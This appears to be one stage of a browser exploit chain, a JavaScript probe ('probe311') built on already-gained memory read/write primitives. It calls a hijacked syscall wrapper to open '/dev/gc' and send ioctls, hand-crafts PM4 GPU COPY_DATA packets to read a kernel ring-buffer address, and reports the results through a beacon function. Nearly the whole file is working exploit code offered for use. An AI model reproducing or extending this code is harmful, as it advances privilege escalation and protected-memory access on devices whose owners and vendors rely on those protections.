// probe311 — read-only: does COPY_DATA with a memory source work?
// Reads the first dword of queue0's ring at the hardware-confirmed vmid-0 VA
// 0xf800044000 (probe309: CP ring base = 0xf800044000 exactly) into 0x226e.
//   pt = a PM4-looking word (0x80000000 / 0xc0.... / 0xffff....) -> memory read works
//   pt = 0xff00000 (oracle default)                           -> copy had no effect
//   async browser crash                                       -> src_sel=1 faults
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131;
const VA_LO = 0x00044000, VA_HI = 0x000000f8; // 0xf800044000
let P = 0, F = 0, ro = 0, fd = -1, fr = -2, rd = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function read_frame() {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100100); // src_sel=1 (memory/TC), dst_sel=0 (register), confirm
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000); // forced dst_hi
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); ro = malloc(16);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  read_frame();
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  fr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  rd = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P311', `fd=${fd}|copy=${fr}|read=${rd}|va=0xf800044000|pt=${h(pt)}|e${e}`);
}
